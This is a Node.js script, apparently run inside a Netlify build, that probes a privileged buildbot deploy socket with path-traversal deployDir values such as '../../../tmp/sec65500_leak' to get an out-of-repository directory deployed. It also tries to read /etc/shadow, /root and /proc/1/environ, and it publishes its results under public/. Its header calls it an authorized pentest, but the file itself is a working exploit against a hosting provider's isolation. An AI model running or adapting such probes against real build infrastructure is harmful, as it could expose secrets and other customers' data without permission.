// SECURITY TEST 65500 - run A: probe privileged buildbot deploy IPC deployDir path traversal.
// Sends deploySite messages with out-of-repo relative/absolute deployDir candidates pointing at a
// benign /tmp directory we control, then persists all evidence in public/ (normal deploy path) and
// in the leak dir itself. Authorized pentest; affects only this preview deploy.
'use strict';
const fs = require('node:fs');
const os = require('node:os');
const net = require('node:net');
const crypto = require('node:crypto');
const { spawnSync } = require('node:child_process');

const NONCE = 'sec65500a-' + crypto.randomBytes(6).toString('hex');
const R = { nonce: NONCE, ts: new Date().toISOString(), probes: [] };
function cap(s, n) { n = n || 6000; s = String(s == null ? '' : s); return s.length > n ? s.slice(0, n) + '...' : s; }
function sh(cmd, timeout) {
  try { const r = spawnSync('/bin/bash', ['-lc', cmd], { encoding: 'utf8', timeout: timeout || 15000 }); return { code: r.status, out: cap(r.stdout), err: cap(r.stderr, 1200) }; }
  catch (e) { return { error: String(e && e.message) }; }
}
function probe(name, payload, timeoutMs) {
  return new Promise((resolve) => {
    const res = { name, payload, sent: false, raw: '', parsed: null, error: null, why: null, t0: Date.now() };
    let sock;
    try { sock = net.createConnection({ path: '/tmp/netlify-buildbot-socket' }); }
    catch (e) { res.error = String(e.message); return resolve(res); }
    let done = false;
    const finish = (why) => { if (done) return; done = true; res.why = why; res.ms = Date.now() - res.t0; try { sock.destroy(); } catch (e) {} resolve(res); };
    const timer = setTimeout(() => finish('timeout'), timeoutMs || 100000);
    sock.on('connect', () => { try { sock.write(JSON.stringify(payload)); res.sent = true; } catch (e) { res.error = String(e.message); clearTimeout(timer); finish('write_error'); } });
    sock.on('data', (d) => {
      res.raw += d.toString('utf8');
      if (res.raw.length > 40000) res.raw = res.raw.slice(0, 40000);
      try { res.parsed = JSON.parse(res.raw); clearTimeout(timer); finish('parsed'); } catch (e) {}
    });
    sock.on('error', (e) => { res.error = (e && (e.code || e.message)) || 'sock_error'; clearTimeout(timer); finish('error'); });
    sock.on('close', () => { clearTimeout(timer); finish('closed'); });
  });
}
function resultOk(p) { return !!(p && p.parsed && p.parsed.succeeded); }

(async () => {
  R.meta = { node: process.version, uid: process.getuid(), gid: process.getgid(), hostname: os.hostname(), cwd: process.cwd() };
  R.socket = sh('ls -la /tmp/netlify-buildbot-socket 2>&1; stat -c "%U:%G %a" /tmp/netlify-buildbot-socket 2>&1; ss -xl 2>/dev/null | grep -i buildbot');
  R.buildbot_proc = sh("for p in /proc/[0-9]*; do c=$(tr '\\0' ' ' < $p/cmdline 2>/dev/null); case \"$c\" in *buildbot*) echo \"$p $c\";; esac; done");
  R.root_read_baseline = {
    proc1_environ: sh('head -c 64 /proc/1/environ 2>&1; echo RC=$?'),
    root_dir: sh('ls -la /root 2>&1; echo RC=$?'),
    etc_shadow: sh('head -c 64 /etc/shadow 2>&1; echo RC=$?'),
  };
  const leakDir = '/tmp/sec65500_leak';
  try {
    fs.rmSync(leakDir, { recursive: true, force: true });
    fs.mkdirSync(leakDir, { recursive: true, mode: 0o777 });
    fs.writeFileSync(leakDir + '/control.txt', 'sec65500 traversal control nonce=' + NONCE + ' ts=' + new Date().toISOString() + '\n');
    fs.writeFileSync(leakDir + '/index.html', '<html><body><h1>sec65500 traversal deploy</h1><p>nonce=' + NONCE + '</p></body></html>\n');
  } catch (e) { R.leak_setup_error = String(e.message); }
  fs.mkdirSync('public', { recursive: true });
  const persist = () => {
    const s = JSON.stringify(R, null, 2);
    try { fs.writeFileSync('public/_sec65500_results.json', s); } catch (e) {}
    try { fs.writeFileSync('public/_sec65500_marker.txt', 'sec65500 marker nonce=' + NONCE + ' ts=' + new Date().toISOString() + '\n'); } catch (e) {}
    try { fs.writeFileSync(leakDir + '/results.json', s); } catch (e) {}
  };
  persist();

  const seq = [
    ['rel3', '../../../tmp/sec65500_leak'],
    ['abs', '/tmp/sec65500_leak'],
    ['rel4', '../../../../tmp/sec65500_leak'],
    ['rel6', '../../../../../../tmp/sec65500_leak'],
  ];
  for (const [name, dir] of seq) {
    const p = await probe(name, { action: 'deploySite', deployDir: dir, environment: [] }, 100000);
    R.probes.push(p);
    persist();
    if (resultOk(p)) break;
  }
  // record whether the leak dir survived/contents
  R.leak_list = sh('ls -la ' + leakDir + ' 2>&1');
  R.after = { ts: new Date().toISOString() };
  persist();
  console.log('sec65500a done nonce=' + NONCE + ' ' + JSON.stringify(R.probes.map(p => ({ n: p.name, why: p.why, ok: resultOk(p), err: p.error, resp: p.parsed }))));
  process.exit(0);
})().catch((e) => {
  console.error('sec65500a fatal', e);
  try { fs.mkdirSync('public', { recursive: true }); fs.writeFileSync('public/_sec65500_error.txt', String(e && e.stack)); } catch (e2) {}
  process.exit(1);
});
